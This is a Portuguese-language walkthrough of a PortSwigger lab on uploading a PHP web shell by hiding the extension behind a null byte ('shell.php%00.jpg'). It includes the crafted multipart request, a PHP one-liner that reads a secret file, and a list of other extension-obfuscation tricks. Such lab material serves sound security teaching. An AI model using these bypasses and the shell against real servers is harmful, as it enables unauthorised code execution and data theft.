# Lab 05 — Web Shell Upload via Obfuscated File Extension

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-obfuscated-file-extension  
**Categoria:** File Upload

## Objetivo

Explorar null byte injection no parâmetro `filename` para fazer o servidor salvar o arquivo como `.php` enquanto a validação da blacklist enxerga a extensão `.jpg`.

## Vulnerabilidade

A validação da blacklist lê o `filename` como string completa e detecta a extensão `.jpg` (aparentemente segura). Porém, ao salvar o arquivo, a função de nível baixo em C interpreta `%00` (null byte) como terminador de string, truncando o nome em `shell.php` e descartando o sufixo `.jpg`.

## Passos para resolver

1. Faça login com `wiener:peter`
2. Tente upload normal de `shell.php` — bloqueado pela blacklist
3. Intercepte no Burp e mude o `filename` para `shell.php%00.jpg`
4. Mantenha o Content-Type como `image/jpeg`
5. Envie a requisição

O que acontece internamente:
- Validação lê `shell.php%00.jpg` → a extensão final vista é `.jpg` → passa na blacklist
- Ao salvar, a função C de baixo nível interpreta `%00` como terminador de string
- O arquivo é salvo como `shell.php`

6. Acesse `GET /files/avatars/shell.php` para obter o segredo

## Payload / Arquivo malicioso

```
Content-Disposition: form-data; name="avatar"; filename="shell.php%00.jpg"
Content-Type: image/jpeg

<?php echo file_get_contents('/home/carlos/secret'); ?>
```

Outras técnicas de ofuscação de extensão:

```
shell.php%00.jpg          (null byte)
shell.php%0a.jpg          (newline)
shell.PHP                 (case variation)
shell.php.                (trailing dot — Windows remove trailing dots)
shell.php%20              (trailing space — Windows remove)
shell.pHp5                (case + versão alternativa)
shell.php::$DATA          (NTFS alternate data stream — Windows)
```

## Por que funciona

Linguagens como C terminam strings no primeiro byte `\x00` (null byte). Quando o código PHP legacy usa funções C internas para manipular o nome do arquivo, o sufixo após o null byte é simplesmente ignorado. A validação — implementada em uma camada de abstração mais alta — não tem esse comportamento e lê a string completa incluindo o `.jpg`. O resultado é uma discrepância fatal entre o que é validado e o que é salvo.
